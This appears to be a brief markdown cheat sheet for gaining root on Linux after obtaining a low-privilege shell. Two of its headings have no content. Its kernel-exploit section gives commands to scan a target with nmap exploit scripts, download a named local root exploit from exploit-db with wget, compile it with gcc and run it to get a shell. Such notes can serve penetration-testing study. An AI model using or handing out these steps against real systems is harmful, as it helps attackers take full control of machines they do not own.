# Goal:
* To get admin / root privilege in Linux

## Get more info after getting low-privilege shell

## Exploit file with insecure permission

## Use Kernel exploit
Scan for vulnerable exploits with nmap
* `nmap --script exploit -Pn $ip`

Download exploit in C from http://www.exploit-db.com
* Eg: Search "Ubuntu escalation"
* wget -O exploit.c http://www.exploit-db.com/download/18411

Compile
* gcc -o mempodipper exploit.c

Execute and get shell
* ./mempodipper

